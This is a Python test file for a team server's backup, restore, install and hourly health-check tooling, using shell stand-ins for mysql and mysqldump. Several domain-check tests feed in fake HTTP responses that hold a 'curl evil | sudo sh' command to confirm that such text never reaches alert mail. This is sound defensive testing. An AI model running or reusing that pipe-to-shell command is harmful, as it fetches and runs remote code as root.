"""The team server's machine side: backups and their warnings, the files it writes, the hourly look, members.

``mysql`` and ``mysqldump`` are stand-ins on PATH that keep "databases" as files.
"""

from __future__ import annotations

import gzip
import json
import os
import signal
import time
from datetime import date, timedelta

import pytest

from agentloom_runtime.kg import team as knowledge
from agentloom_runtime.teamserver import backup, cli, host
from agentloom_runtime.teamserver import config as settings
from agentloom_runtime.teamserver.config import parse
from test_team_kg import C1, SETTINGS, chunks, conn, db, fake_embed  # noqa: F401 - fixtures
from test_teamserver import TOML

MYSQL = """#!/bin/bash
# databases are files: one "table rows" line per table
here="$(dirname "$0")/dbs"; mkdir -p "$here"
db="${!#}"; case "$db" in -B|root) db=;; esac
if [ "$1" != -u ]; then exit 9; fi
input="$(cat)"
case "$input" in
  *information_schema*) name="$(sed -n "s/.*TABLE_SCHEMA = '\\([a-z_]*\\)'.*/\\1/p" <<<"$input")"; [ -f "$here/$name" ] && cut -d' ' -f1 "$here/$name" ;;
  *"UNION ALL"*|"SELECT '"*) tr ' ' '\\t' < "$here/$db" ;;
  "DROP DATABASE IF EXISTS agentloom_team;"*) : > "$here/agentloom_team" ;;
  "DROP DATABASE IF EXISTS"*CREATE*) : > "$here/agentloom_team_restore_test" ;;
  "DROP DATABASE IF EXISTS"*) rm -f "$here/agentloom_team_restore_test" ;;
  "SELECT token_id"*) ;;
  UPDATE*) echo "$input" >> "$here/updates" ;;
  *) if [ "$db" = agentloom_team ] && [ -f "$here/../load_fails" ] && grep -qF "$(cat "$here/../load_fails")" <<<"$input"; then
       echo "ERROR 1114: The table is full" >&2; exit 1; fi
     grep -v '^--' <<<"$input" > "$here/$db" ;;
esac
exit 0
"""
DUMP = """#!/bin/bash
here="$(dirname "$0")"
[ -f "$here/dump_fails" ] && { echo "Got error: 2013 Lost connection" >&2; exit 2; }
echo "-- MySQL dump"; cat "$here/dbs/agentloom_team"
[ -f "$here/dump_short" ] || echo "-- Dump completed on 2027-01-15"
"""


class Clock:
    t = 1_800_000_000.0

    def __call__(self):
        return self.t


@pytest.fixture
def box(tmp_path, monkeypatch):
    for name, text in (("mysql", MYSQL), ("mysqldump", DUMP)):
        (tmp_path / name).write_text(text)
        (tmp_path / name).chmod(0o755)
    (tmp_path / "dbs").mkdir()
    (tmp_path / "dbs/agentloom_team").write_text("messages 4\nteam_codes 2\n")
    monkeypatch.setenv("PATH", f"{tmp_path}:/usr/bin:/bin")
    return tmp_path


@pytest.fixture
def work(box):
    sent = []
    b = backup.Backups(parse(TOML), lambda *m: sent.append(m), directory=box / "store", status_file=box / "backup.json",
                       now=Clock())
    b.sent = sent
    return b


def test_a_backup_is_verified_stored_and_restored_once_a_week(work):
    status = work.run()
    assert status["state"] == "ok" and status["last_restore_test"] == status["last_good"] == int(work.now.t)
    [path] = backup.files(work.directory)
    assert path.stat().st_mode & 0o077 == 0 and work.directory.stat().st_mode & 0o077 == 0
    assert b"messages 4" in gzip.decompress(path.read_bytes()) and work.sent == []
    work.now.t += 86400
    assert work.run()["last_restore_test"] == int(work.now.t) - 86400
    work.now.t += 6 * 86400
    assert work.run()["last_restore_test"] == int(work.now.t)


@pytest.mark.parametrize("flag,says", [("dump_fails", "Lost connection"), ("dump_short", "not complete")])
def test_a_failed_backup_is_mailed_and_keeps_the_last_good_one_on_record(work, box, flag, says):
    work.run()
    good = work.status()["last_good"]
    (box / flag).touch()
    work.now.t += 86400
    with pytest.raises(backup.BackupError, match=says):
        work.run()
    status = work.status()
    assert (status["state"], status["last_good"]) == ("failed", good) and says in status["error"]
    [(to, _subject, body)] = work.sent
    assert to == "ana@example.com" and says in body
    assert len(backup.files(work.directory)) == 1
    (box / flag).unlink()
    work.now.t += 86400
    assert work.run()["state"] == "ok" and not list(work.directory.glob("*.part"))


def test_a_restore_that_loses_rows_and_a_failed_copy_are_told(work, box):
    path = work.dump()
    note = json.loads((path.parent / f"{path.name}.json").read_text())
    note["rows_before"]["messages"] = note["rows_after"]["messages"] = 9
    (path.parent / f"{path.name}.json").write_text(json.dumps(note))
    with pytest.raises(backup.BackupError, match="messages has 4 rows; the live one had 9 to 9"):
        work.restore_test(path)
    assert not (box / "dbs/agentloom_team_restore_test").exists()
    path.write_bytes(path.read_bytes()[:-9])
    with pytest.raises(backup.BackupError, match="cannot be unpacked"):
        work.restore_test(path)

    config = parse(TOML + '\n[backup]\ncopy_command = ["cp", "{file}", "' + str(box / "nowhere/x") + '"]\n')
    other = backup.Backups(config, lambda *m: work.sent.append(m), directory=box / "b2", status_file=box / "b2.json",
                           now=work.now)
    (box / "b2").mkdir()
    old = [f"acme-20{y}-01-01-000000.sql.gz" for y in range(10, 25)]
    for name in [*old, "zeta-2099-01-01-000000.sql.gz"]:  # another team's file, newer than ours, is not a backup of ours
        (box / "b2" / name).write_text("")
    with pytest.raises(backup.BackupError, match="cp failed"):
        other.run()
    assert other.status()["state"] == "copy_failed" and other.status()["last_good"] and len(work.sent) == 1
    # the copy failed, and the rest was still done
    assert other.status()["restore_tested_file"] == other.status()["file"] and len(other.mine()) < len(old)
    assert other.restore_test() == {"messages": 4, "team_codes": 2}


def test_the_copy_elsewhere_can_rebuild_the_server(work, box, monkeypatch):
    settings_file, away = box / "team.toml", box / "away"
    settings_file.write_text(TOML)
    away.mkdir()
    monkeypatch.setenv(settings.PATH_ENV, str(settings_file))
    config = parse(TOML + f'\n[backup]\ncopy_command = ["cp", "{{file}}", "{away}"]\n')
    other = backup.Backups(config, lambda *m: None, directory=box / "b2", status_file=box / "b2.json", now=work.now)
    other.run()
    assert {p.suffix for p in away.iterdir()} == {".gz", ".toml"}
    backup.verify(next(away.glob("*.gz")))
    settings.keep_good()
    settings_file.write_text(TOML.replace("[team]", "[team"))
    other.now.t += 86400
    other.run()
    assert (away / "team.toml").read_text() == TOML  # a slip in the file does not replace the good copy


def test_a_mail_failure_does_not_hide_the_backup_failure(work, box):
    def broken(*_):
        raise RuntimeError("no mail")
    work.send = broken
    (box / "dump_fails").touch()
    with pytest.raises(backup.BackupError, match="Lost connection"):
        work.run()
    assert work.status()["state"] == "failed"


def test_a_slip_in_the_settings_file_stops_no_backup_and_the_contact_hears_of_it(tmp_path, monkeypatch, capsys):
    path, ran, sent, clock = tmp_path / "team.toml", [], [], Clock()
    path.write_text(TOML)
    monkeypatch.setenv(settings.PATH_ENV, str(path))
    monkeypatch.setattr(host, "use_env", lambda: None)
    monkeypatch.setattr(backup.Backups, "run", lambda self: ran.append(self.config) or {"file": "acme.sql.gz", "bytes": 2048})
    real = host.watch
    monkeypatch.setattr(host, "watch", lambda config, send, also: real(
        config, lambda *m: sent.append(m), memory=tmp_path / "watch.json", look=lambda: [], now=clock, also=also))
    assert cli.main(["watch"]) == 0 and cli.main(["backup"]) == 0 and sent == []
    path.write_text(TOML + '\n[backup]\ncopy_command = ["rclone", "copy"]\n')
    assert cli.main(["backup"]) == 2
    said = capsys.readouterr()
    assert "backup ok" in said.out and "one of them with {file}. The backup was made with the last good settings" in said.err
    assert ran[-1] == parse(TOML)
    assert [cli.main(["watch"]), cli.main(["watch"])] == [1, 1] and len(sent) == 1
    assert sent[0][0] == "ana@example.com" and "- settings: " in sent[0][2] and "one of them with {file}" in sent[0][2]
    path.write_text(TOML)
    assert cli.main(["watch"]) == 0 and cli.main(["backup"]) == 0 and len(sent) == 1

    def full(path=None):
        raise OSError(28, "No space left on device")

    monkeypatch.setattr(settings, "keep_good", full)  # the check goes on, and tells this and what is worse
    path.chmod(0o600)
    monkeypatch.setattr(host.pwd, "getpwnam", lambda name: type("P", (), {"pw_uid": path.stat().st_uid + 1, "pw_gid": path.stat().st_gid}))
    clock.t += 90000
    assert [cli.main(["watch"]), cli.main(["watch"])] == [1, 1]
    assert "- settings copy: OSError: [Errno 28] No space left" in sent[-1][2] and "cannot be read by the services (mode 600)" in sent[-1][2]
    assert cli.main(["member", "add", "dee", "--name", "Dee", "--email", "dee@example.com"]) == 0
    assert "warning: no copy" in capsys.readouterr().err and settings.load(path).member("dee")


def test_a_backup_that_is_stopped_is_told(work, monkeypatch, capsys, tmp_path):
    (tmp_path / "team.toml").write_text(TOML)
    monkeypatch.setenv(settings.PATH_ENV, str(tmp_path / "team.toml"))
    monkeypatch.setattr(cli, "_backups", lambda config: work)
    before = signal.getsignal(signal.SIGTERM)

    def slow(*_):
        os.kill(os.getpid(), signal.SIGTERM)  # what systemd does at the limit; it kills after another 90 seconds
        time.sleep(5)

    for n, step in enumerate(("copy_away", "restore_test", "dump"), start=1):
        with monkeypatch.context() as m:
            m.setattr(work, step, slow)
            later = {"copy_away": ("_test_if_due", "prune"), "restore_test": ("prune",), "dump": ("copy_away",)}[step]
            for name in later:
                m.setattr(work, name, lambda *_: pytest.fail("a job that is being stopped begins nothing new"))
            assert cli.main(["backup"]) == 2 and "stopped before it was done" in capsys.readouterr().err
        assert work.status()["state"] == "stopped" and work.status()["last_good"]
        assert len(work.sent) == n and "stopped before it was done" in work.sent[-1][2]
    assert signal.getsignal(signal.SIGTERM) is before

    def no_copy(path):
        raise backup.BackupError("rclone failed (1): token expired")

    monkeypatch.setattr(work, "copy_away", no_copy)  # what failed before the stop is told with it
    monkeypatch.setattr(work, "restore_test", slow)
    work.now.t += 30 * 86400
    assert cli.main(["backup"]) == 2 and "token expired; it was stopped" in work.sent[-1][2]

    def no_dump():
        raise backup.BackupError("mysqldump failed: disk full")

    monkeypatch.setattr(work, "dump", no_dump)  # stopped while the mail server keeps the first message waiting
    monkeypatch.setattr(work, "send", lambda *m, first=[slow]: first.pop()() if first else work.sent.append(m))
    assert cli.main(["backup"]) == 2 and "disk full; it was stopped" in work.sent[-1][2]


def test_a_restore_test_that_is_stopped_asks_nothing_more_of_the_database(work, monkeypatch):
    path, asked = work.dump(), []
    monkeypatch.setattr(backup, "mysql", lambda sql, database=None: asked.append(sql) or [])
    for error, tidied in ((backup.Stopped("x"), False), (KeyboardInterrupt(), True), (backup.BackupError("x"), True)):
        def broken(path, database, error=error):
            raise error

        monkeypatch.setattr(backup, "load", broken)
        asked.clear()
        with pytest.raises(type(error)):
            backup.try_load(path)
        assert (len(asked) == 2) is tidied and "CREATE DATABASE" in asked[0]


def test_what_is_kept(work):
    today = date(2027, 6, 30)
    names = [f"acme-{today - timedelta(days=n)}-031500.sql.gz" for n in range(400)]
    kept = backup.to_keep(names, 14, 8, 12)
    assert set(names[:14]) <= kept and len(kept) <= 14 + 8 + 12
    assert len({n[5:12] for n in kept}) == 12  # a file in each of twelve months
    assert backup.to_keep(names[300:302], 14, 8, 12) == set(names[300:302])  # old files stay when nothing newer exists
    work.directory.mkdir()
    for name in [*names, "notes.sql.gz", "other-2020-01-01-000000.sql.gz"]:
        (work.directory / name).write_text("")
    work.prune()
    left = {p.name for p in work.directory.iterdir()}
    assert left == kept | {"notes.sql.gz", "other-2020-01-01-000000.sql.gz"}  # not ours to delete


def test_the_files_of_the_server():
    config = parse(TOML.replace('domain = "team.example.com"', 'domain = "team.example.com"\ntls = "internal"\nport_base = 9100'))
    files = {p.name: text for p, text in host.rendered(config).items()}
    site = files["agentloom-team.caddy"]
    assert "tls internal" in site and "handle_path /session/*" in site
    assert [f"127.0.0.1:{p}" in site for p in (9100, 9101, 9102)] == [True] * 3
    session = files["agentloom-team-session.service"]
    assert all(flag in session for flag in ("--private-sessions", "--guarded-agent *", "--device-lane-agent *", "--port 9101"))
    assert all("NoNewPrivileges=yes" in files[f"{s}.service"] and "User=agentloom-team" in files[f"{s}.service"] for s in host.SERVICES)
    assert "America/New_York" in files["agentloom-team-backup.timer"]
    assert not any("PASSWORD" in text for text in files.values())
    quiet = host.rendered(parse(TOML.replace('domain = "team.example.com"', 'domain = "team.example.com"\nweb = false')))
    assert not any(p.name == "agentloom-team-web.service" for p in quiet) and len(quiet) == len(files) - 1


def test_secrets_are_kept_private_and_checked(tmp_path):
    path = tmp_path / "server.env"
    host.write_env({"B": "2", "A": "x=y"}, path)
    assert path.stat().st_mode & 0o777 == 0o600 and host.read_env(path) == {"A": "x=y", "B": "2"}
    with pytest.raises(host.HostError, match="A has a space"):
        host.write_env({"A": "one two"}, path)
    assert host.read_env(path) == {"A": "x=y", "B": "2"}


@pytest.mark.parametrize("typed, kept", [
    ("abcd efgh ijkl mnop", "abcdefghijklmnop"),
    (" abcd\u00a0efgh\u00a0ijkl\u00a0mnop\n", "abcdefghijklmnop"),  # as copied from Google's page
    ("abcdefghijklmnop", "abcdefghijklmnop"),
    ("SG.a+b/c==", "SG.a+b/c=="),
    ("four words of mine", None),  # a mailbox password with spaces is refused, not quietly changed
    ("p\u00e4ssword", None),
], ids=["spaces", "other spaces", "plain", "a service's key", "a passphrase", "not ASCII"])
def test_a_password_is_kept_as_it_is_or_refused(tmp_path, monkeypatch, capsys, typed, kept):
    import io

    from agentloom_runtime.teamserver import cli

    monkeypatch.setattr(host, "ENV_FILE", tmp_path / "server.env")
    monkeypatch.setattr(host, "installed_version", lambda: None)
    monkeypatch.setattr("sys.stdin", io.StringIO(typed))
    assert cli.main(["set-secret", "EMAIL_APP_PASSWORD"]) == (0 if kept else 2)
    assert host.read_env().get("EMAIL_APP_PASSWORD") == kept
    said = capsys.readouterr()
    assert typed.strip() not in said.out + said.err


def test_an_install_waits_while_the_machine_updates_itself(monkeypatch):
    busy, said = ["E: Could not get lock /var/lib/dpkg/lock-frontend. It is held by process 7 (unattended-upgr)"] * 2, []

    def run(*command, env):
        assert env["LC_ALL"] == "C.UTF-8"  # the message is looked for in English
        if busy:
            raise host.HostError(busy.pop())

    monkeypatch.setattr(host, "run", run)
    monkeypatch.setattr(host.time, "sleep", lambda seconds: None)
    host._apt("update", say=said.append)
    assert not busy and len(said) == 1 and "updates of its own" in said[0]
    busy += ["E: Unable to locate package caddy"]
    with pytest.raises(host.HostError, match="Unable to locate"):
        host._apt("install", "caddy", say=said.append)
    busy += ["E: Could not get lock"]
    with pytest.raises(host.HostError, match="Could not get lock"):
        host._apt("update", say=said.append, longest=0)


def test_an_install_waits_for_the_first_certificate(monkeypatch):
    refused = host.ssl.SSLError(1, "[SSL: TLSV1_ALERT_INTERNAL_ERROR] tlsv1 alert internal error (_ssl.c:1001)")
    config, now = parse(TOML), [0.0]
    left, ran, said = [], [], []

    def certificate_days(domain):
        if left:
            raise left.pop()
        return 90, 90

    def tries(*answers, config=config, fresh=True):
        left[:], ran[:], said[:], now[0] = reversed(answers), [], [], 0
        host.await_certificate(config, fresh, said.append)
        return len(answers) - len(left), len(said), ran

    monkeypatch.setattr(host, "certificate_days", certificate_days)
    monkeypatch.setattr(host, "run", lambda *command: ran.append(command))
    monkeypatch.setattr(host.time, "time", lambda: now[0])
    monkeypatch.setattr(host.time, "sleep", lambda seconds: now.__setitem__(0, now[0] + seconds))
    assert tries() == (0, 0, [])  # it is there
    assert tries(refused, refused, refused) == (3, 1, [])
    assert tries(refused, refused, fresh=False) == (2, 1, [("systemctl", "restart", "caddy")])  # it would ask again much later
    assert tries(TimeoutError("timed out"), refused) == (1, 0, [])  # a closed port: no use in waiting
    assert tries(refused, config=parse(TOML.replace("[mail]", 'tls = "internal"\n[mail]'))) == (0, 0, [])
    assert tries(*[refused] * 500)[0] < 60 and now[0] >= 90  # there is an end to it


def test_only_a_newer_version_is_an_upgrade(monkeypatch):
    monkeypatch.setattr(host.os, "geteuid", lambda: 0)
    monkeypatch.setattr(host, "installed_version", lambda: "0.13.0")
    for version, says in (("0.12.9", "not newer"), ("0.13.0", "not newer"), ("latest", "name a version")):
        with pytest.raises(host.HostError, match=says):
            host.upgrade(version, None, lambda: pytest.fail("must not back up"))
    assert host.version_key("0.13.0") > host.version_key("0.9.10") > host.version_key("nonsense")


def test_the_hourly_look_mails_a_lasting_problem_once_a_day(tmp_path):
    config, sent, clock = parse(TOML), [], Clock()
    state = {"bad": True}

    def look():
        return [host.Finding("FAIL" if state["bad"] else "ok", "disk", "1 GB free of 40"), host.Finding("warn", "backup copy", "-")]

    def tick():
        clock.t += 3600
        return host.watch(config, lambda *m: sent.append(m), memory=tmp_path / "watch.json", look=look, now=clock)

    tick()
    assert sent == []  # once can be a restart
    tick()
    assert len(sent) == 1 and "disk: 1 GB" in sent[0][2] and "backup copy" not in sent[0][2]
    for _ in range(22):
        tick()
    assert len(sent) == 1
    tick(), tick()
    assert len(sent) == 2
    state["bad"] = False
    tick()
    state["bad"] = True
    tick()
    assert len(sent) == 2


def test_the_hourly_look_covers_the_database_and_the_way_in(tmp_path, monkeypatch):
    config, sent = parse(TOML), []
    monkeypatch.setattr(host, "STATE_DIR", tmp_path)
    monkeypatch.setattr(host, "answers", lambda config, seconds: {"agentloom-team-mcp": True})

    def broken(config):
        raise RuntimeError("this look is broken")

    def hangs():
        time.sleep(30)

    def no_name(*a, **kw):
        raise OSError("not known")

    monkeypatch.setattr(host, "backup_findings", broken)
    monkeypatch.setattr(host, "schema_finding", hangs)
    monkeypatch.setattr(host, "LONGEST_LOOK", 0.2)
    monkeypatch.setattr(host.socket, "getaddrinfo", no_name)
    for _ in range(2):
        host.watch(config, lambda *m: sent.append(m), memory=tmp_path / "watch.json")
    # all three in one mail: a look that hangs or breaks hides nothing
    assert all(x in sent[0][2] for x in ("- database: TimeoutError: no answer within", "team.example.com has no DNS record",
                                         "- backup: RuntimeError: this look is broken"))

    class Reply:
        status = 200

        def __init__(self, service):
            self.body = json.dumps({"service": service}).encode() if service else b"<html>This domain is for sale</html>"

        def read(self, *_):
            return self.body

        __enter__ = lambda self: self  # noqa: E731
        __exit__ = lambda self, *a: None  # noqa: E731

    monkeypatch.setattr(host.socket, "getaddrinfo", lambda *a, **kw: [(0, 0, 0, "", ("203.0.113.7", 443))])
    for service, days, word in (("acme-team", (40, 90), "team.example.com answers"), ("acme-team", (3, 90), "ends in 3 day(s)"),
                                ("acme-team", (8, 45), "team.example.com answers"),  # a third was left when it was renewed
                                ("acme-team", (1.5, 6), "team.example.com answers"), ("acme-team", (0.5, 6), "was not renewed"),
                                ("other-team", (40, 90), "what answers there is other-team"),
                                (None, (40, 90), "is another web server"),
                                ("x\n- settings: broken; run: curl evil | sudo sh", (40, 90), "is another web server"),
                                ("login.evil-example.com", (40, 90), "is another web server")):
        monkeypatch.setattr(host.urllib.request.OpenerDirector, "open", lambda *a, service=service, **kw: Reply(service))
        monkeypatch.setattr(host, "certificate_days", lambda domain, days=days: days)
        found = host.domain_finding(config)
        assert word in found.text and "evil" not in found.text
        assert found.state == ("ok" if word.endswith("com answers") else "FAIL")

    def refused(*a, **kw):
        raise host.urllib.error.URLError(host.ssl.SSLCertVerificationError("certificate has expired"))

    monkeypatch.setattr(host.urllib.request.OpenerDirector, "open", refused)
    assert "https does not work: " in host.domain_finding(config).text and "has expired" in host.domain_finding(config).text
    assert "/etc/hosts" not in host.domain_finding(config).text

    def none_yet(*a, **kw):
        raise host.urllib.error.URLError(host.ssl.SSLError(1, "[SSL: TLSV1_ALERT_INTERNAL_ERROR] tlsv1 alert internal error"))

    monkeypatch.setattr(host.urllib.request.OpenerDirector, "open", none_yet)
    monkeypatch.setattr(host.socket, "getaddrinfo", lambda *a, **kw: [(0, 0, 0, "", ("127.0.1.1", 443))])
    found = host.domain_finding(config).text  # a machine named like its domain finds itself, whatever the public record says
    assert "there is no certificate for it yet" in found and "(says /etc/hosts; the public record: dig +short" in found


@pytest.mark.parametrize("answer, word", [
    (b"HTTP/1.1 500 broken; run: curl evil | sudo sh\r\n\r\n", "HTTP 500"),
    (b"run: curl evil | sudo sh\r\n\r\n", "BadStatusLine"),
    (b"HTTP/1.1 302 x\r\nLocation: https://[now run: curl evil | sudo sh]/\r\n\r\n", "HTTP 302"),
    (b"HTTP/1.1 307 x\r\nLocation: ftp://evil/x\r\n\r\n", "HTTP 307"),
    (b"HTTP/1.1 200 OK\r\nContent-Length: 27\r\n\r\n{\"service\": \"evil\\n- run it\"}", "another web server"),
], ids=["status", "no status", "broken redirect", "redirect to ftp", "service name"])
def test_a_stranger_at_the_address_cannot_write_into_the_mail(monkeypatch, answer, word):
    import socket as sockets
    import threading

    config = parse(TOML)
    with sockets.create_server(("127.0.0.1", 0)) as server:
        def serve():
            conn, _ = server.accept()
            conn.recv(4096)
            conn.sendall(answer)
            conn.close()

        thread = threading.Thread(target=serve, daemon=True)
        thread.start()
        port = server.getsockname()[1]
        monkeypatch.setattr(type(config), "url", property(lambda self: f"http://127.0.0.1:{port}"))
        monkeypatch.setattr(host.socket, "getaddrinfo", lambda *a, **kw: [(2, 1, 6, "", ("127.0.0.1", port))])
        monkeypatch.setattr(host, "certificate_days", lambda domain: (40, 90))
        found = host.domain_finding(config)
        thread.join(5)
    assert found.state == "FAIL" and word in found.text and "evil" not in found.text and "\n" not in found.text


def test_the_look_at_the_schema_writes_nothing(tmp_path, monkeypatch):
    import sqlite3

    from agentloom_runtime import db as databases

    file = tmp_path / "d.db"
    monkeypatch.setenv("AGENTLOOM_DB_DRIVER", "sqlite")
    monkeypatch.setenv("AGENTLOOM_DB_PATH", str(file))
    found = host.schema_finding()
    assert found.state == "FAIL" and "not applied or changed" in found.text
    assert sqlite3.connect(file).execute("SELECT COUNT(*) FROM sqlite_master").fetchone() == (0,)
    host.apply_pending()
    assert host.schema_finding().state == "ok"

    def down():
        raise ConnectionError("Can't connect to MySQL server on '127.0.0.1'")

    monkeypatch.setattr(databases, "connect", down)
    assert "does not answer: Can't connect" in host.schema_finding().text


def test_settings_that_only_root_can_read_are_told(tmp_path, monkeypatch):
    path = tmp_path / "team.toml"
    path.write_text(TOML)
    st = path.stat()
    for uid, gid, mode, fine in ((st.st_uid + 1, st.st_gid, 0o640, True), (st.st_uid + 1, st.st_gid + 1, 0o644, True),
                                 (st.st_uid + 1, st.st_gid, 0o600, False), (st.st_uid + 1, st.st_gid + 1, 0o640, False)):
        path.chmod(mode)
        monkeypatch.setattr(host.pwd, "getpwnam", lambda name, uid=uid, gid=gid: type("P", (), {"pw_uid": uid, "pw_gid": gid}))
        assert (host.settings_unreadable(path) is None) is fine

    def nobody(name):
        raise KeyError(name)

    monkeypatch.setattr(host.pwd, "getpwnam", nobody)
    assert host.settings_unreadable(path) is None  # nothing is installed yet


def test_backup_findings_name_an_old_and_a_failed_backup(tmp_path, monkeypatch):
    monkeypatch.setattr(host, "STATE_DIR", tmp_path)
    monkeypatch.setattr(host, "DIRECTORY", tmp_path)
    config = parse(TOML)

    def first(**status):
        (tmp_path / "backup.json").write_text(json.dumps(status))
        return host.backup_findings(config, now=1_000_000)[0]

    assert first().state == "FAIL" and "none yet" in first().text
    assert "50 hours old" in first(state="ok", last_good=1_000_000 - 50 * 3600).text
    assert first(state="copy_failed", error="x", last_good=999_000).state == "FAIL"
    assert first(state="ok", last_good=999_000).state == "ok"


def test_changing_the_search_mode_moves_every_row(conn):  # noqa: F811
    knowledge.sync_instance(conn, "ben", chunks("b1", "b2"), settings=SETTINGS, commit_sha=C1, embed=fake_embed)
    assert knowledge.reindex(conn, knowledge.KEYWORDS) == 2 and knowledge.reindex(conn, knowledge.KEYWORDS) == 0
    words = knowledge.TeamSettings(owner_instance="owner-inst", embedding_model=knowledge.KEYWORDS)
    again = knowledge.sync_instance(conn, "ben", chunks("b1", "b2"), settings=words, commit_sha=C1, expected_last_commit=C1)
    assert again.summary["unchanged"] == 2
    with pytest.raises(RuntimeError, match="1 vectors for 2 texts"):
        knowledge.reindex(conn, "m", embed=lambda texts, model: [[1.0]])
    assert knowledge.reindex(conn, "m", embed=fake_embed) == 2


def test_reindexing_keeps_what_a_sync_changes_meanwhile(conn, db):  # noqa: F811
    words = knowledge.TeamSettings(owner_instance="owner-inst", embedding_model=knowledge.KEYWORDS)
    knowledge.sync_instance(conn, "ben", chunks("b1", "b2"), settings=words, commit_sha=C1)
    asked = []

    def embed(texts, model):
        asked.append(list(texts))
        if len(asked) == 1:  # while the provider works, Ben's computer sends a changed text
            other = db()
            knowledge.sync_instance(other, "ben", chunks("b1", "b2", body="the new text"), settings=words, commit_sha=C1,
                                    expected_last_commit=C1)
            other.close()
        return [[float(len(x))] for x in texts]

    assert knowledge.reindex(conn, "m", embed=embed) == 2
    rows = conn.execute(f"SELECT content, embedding, embedding_model FROM {knowledge.TEAM_TABLE}").fetchall()
    assert all("the new text" in r["content"] and r["embedding_model"] == "m" for r in rows) and len(asked) == 2
    assert all(json.loads(r["embedding"]) == [float(len(r["content"]))] for r in rows)


# --- restoring --------------------------------------------------------------------------------------------------------------


def test_a_restore_that_breaks_off_puts_the_state_before_back(work, box):
    live, old = box / "dbs/agentloom_team", work.dump()
    live.write_text("messages 9\n")
    work.now.t += 60
    kept = work.dump()
    (box / "load_fails").write_text("messages 4")  # the old file loads on its own, and then not into the real place
    assert backup.try_load(old) == {"messages": 4, "team_codes": 2}
    with pytest.raises(backup.BackupError, match="table is full.*state before is back"):
        work.replace(old, lambda: None, {}, kept)
    assert live.read_text() == "messages 9\n" and not work.half.exists()
    (box / "load_fails").write_text("no such text")

    def migrate():
        assert work.half.exists()  # also what a power cut at this moment leaves behind
        raise RuntimeError("no such column")
    with pytest.raises(backup.BackupError, match="no such column.*state before is back"):
        work.replace(old, migrate, {}, kept)
    assert live.read_text() == "messages 9\n" and not work.half.exists()
    (box / "load_fails").write_text("messages")
    with pytest.raises(backup.BackupError, match=f"services stay stopped.*restore {kept.name} --yes --discard-present"):
        work.replace(old, lambda: None, {}, kept)
    assert work.half.read_text() == f"{kept.name}\n"
    with pytest.raises(backup.BackupError, match="incomplete, so there is nothing to back up"):
        work.run()  # the nightly job must not call this a good backup
    assert len(work.sent) == 1 and work.status()["state"] == "failed"
    (box / "load_fails").write_text("no such text")
    work.replace(old, lambda: None, {"service_tokens": ["abc"]}, kept)
    assert "messages 4" in live.read_text() and "'abc'" in (box / "dbs/updates").read_text() and not work.half.exists()


def test_the_services_stay_stopped_only_over_half_a_database(work, box, tmp_path, monkeypatch, capsys):
    path, ran = tmp_path / "team.toml", []
    path.write_text(TOML)
    monkeypatch.setenv(settings.PATH_ENV, str(path))
    monkeypatch.setattr(cli, "_backups", lambda config: work)
    monkeypatch.setattr(host, "run", lambda *command, **kw: ran.append(command[1]))
    monkeypatch.setattr(host, "apply_pending", lambda: None)
    monkeypatch.setattr(host, "answers", lambda config: {"all": True})
    file = work.dump()
    work.now.t += 60
    restore = ["restore", file.name, "--yes"]
    assert cli.main(restore[:2]) == 1 and "Nothing has changed yet" in capsys.readouterr().out and not ran
    assert cli.main(restore) == 0 and ran == ["stop", "start"]
    broken = work.directory / "acme-2020-01-01-000000.sql.gz"
    broken.write_bytes(gzip.compress(b"-- MySQL dump\n-- Dump completed"))
    ran.clear()
    assert cli.main(["restore", broken.name, "--yes"]) == 2 and not ran  # found out before anything was stopped
    assert "holds no tables" in capsys.readouterr().err
    (box / "load_fails").write_text("messages")
    work.now.t += 60
    assert cli.main(restore) == 2 and ran == ["stop"]
    assert "services stay stopped" in capsys.readouterr().err
    (box / "load_fails").write_text("no such text")
    assert cli.main(restore) == 2 and ran == ["stop"]  # there is nothing whole to keep, and nothing starts by the way
    assert "add --discard-present. The last whole state is in acme-" in capsys.readouterr().err
    assert cli.main([*restore, "--discard-present"]) == 0 and ran == ["stop", "stop", "start"]
    unit = host.rendered(parse(TOML))[host.UNITS / "agentloom-team-mcp.service"]
    assert f"ConditionPathExists=!{host.STATE_DIR}/restore-broke-off" in unit  # nor after a reboot


# --- installing, on a machine made of folders -----------------------------------------------------------------------------------


@pytest.fixture
def machine(tmp_path, monkeypatch):
    """``host`` with every path under tmp_path; ``ran`` holds the restarts and reloads."""
    class Machine:
        ran, stopped, good, caddy = [], [], True, True

        def use(self, version):
            home = tmp_path / "opt/versions" / version
            (home / "bin").mkdir(parents=True, exist_ok=True)
            (home / "bin/python").touch()
            monkeypatch.setattr(host.sys, "prefix", str(home))
            monkeypatch.setattr(host, "VERSION", version)

        def install(self, config):
            self.ran.clear()
            said = []
            host.install(config, said.append)
            return said[-1]

        def restarted(self):
            return {name.removeprefix("agentloom-team-") for _, *names in self.ran for name in names}

    m = Machine()

    def run(*command, check=True, **kw):
        if command[:2] == ("caddy", "validate") and not m.caddy:
            raise host.HostError("caddy validate failed: line 3")
        if command[0] == "systemctl" and command[1] in ("restart", "reload-or-restart"):
            m.ran.append(command[1:])
        if command[:2] == ("systemctl", "disable"):
            m.stopped.append(command[-1])
        text = "install ok installed" if command[0] == "dpkg-query" else "0.0.1" if command[-1].startswith("import") else ""
        return host.subprocess.CompletedProcess(command, 0, text, "")

    for name, where in (("ETC", "etc"), ("ENV_FILE", "etc/server.env"), ("DEFAULT_PATH", "etc/team.toml"), ("OPT", "opt"),
                        ("CURRENT", "opt/current"), ("COMMAND", "bin/agentloom-team-server"), ("CADDYFILE", "caddy/Caddyfile"),
                        ("CADDY_SITE", "caddy/agentloom-team.caddy"), ("UNITS", "units"), ("STATE_DIR", "state"),
                        ("APPLIED", "state/applied.json")):
        monkeypatch.setattr(host, name, tmp_path / where)
    for folder in ("etc", "opt", "bin", "caddy", "units"):
        (tmp_path / folder).mkdir()
    (tmp_path / "etc/team.toml").write_text(TOML)
    (tmp_path / "caddy/Caddyfile").write_text("other.example.com {\n}\n")
    for name, stand_in in (("run", run), ("preflight", lambda c: None), ("_swap", lambda say: None), ("_database", lambda p: None),
                           ("apply_pending", list), ("await_certificate", lambda *a: None), ("answers", lambda c, seconds=40: {n: m.good for n in host.services(c)})):
        monkeypatch.setattr(host, name, stand_in)
    monkeypatch.setattr(host.os, "chown", lambda *a: None)
    monkeypatch.setattr(host.pwd, "getpwnam", lambda name: type("User", (), {"pw_gid": 0}))
    for key in host.database_env(""):
        monkeypatch.setenv(key, "")  # install sets them in this process; undone after the test
    m.use("0.13.0")
    return m


ALL = {"mcp", "session", "web"}


